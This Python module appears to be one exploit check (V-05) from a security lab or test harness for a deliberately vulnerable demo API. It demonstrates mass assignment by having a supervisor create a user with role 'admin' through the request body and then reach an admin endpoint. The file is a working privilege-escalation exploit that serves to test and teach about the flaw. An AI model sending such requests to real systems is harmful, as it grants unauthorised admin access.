"""V-05 Mass Assignment (CWE-915) — POST /api/v1/users accepts the role field from the body."""

from __future__ import annotations

import json

from common import SEED_PASSWORD, http, unique_suffix

VULN_ID = "V-05"
TITLE = "Mass Assignment"


def exploit(ctx):
    username = f"escalated.{unique_suffix()}"
    body = {
        "username": username,
        "password": SEED_PASSWORD,
        "display_name": "Escalated Demo (ficticio)",
        "role": "admin",
    }
    resp = http(
        "POST",
        ctx.url("/api/v1/users"),
        headers={**ctx.auth("supervisor"), "Content-Type": "application/json"},
        body=json.dumps(body),
    )
    if resp.status != 201:
        return False, f"HTTP {resp.status}: {resp.body[:140]}"
    created = resp.json() or {}
    if created.get("role") != "admin":
        return False, f"created user role forced to {created.get('role')!r}"
    token = ctx.login(username)
    admin = http(
        "GET",
        ctx.url("/api/v1/admin/users"),
        headers={"Authorization": f"Bearer {token}"} if token else {},
    )
    if admin.status == 200:
        return True, f"supervisor created role=admin user {username} and reached /api/v1/admin/users"
    return False, f"admin user created but /api/v1/admin/users answered HTTP {admin.status}"
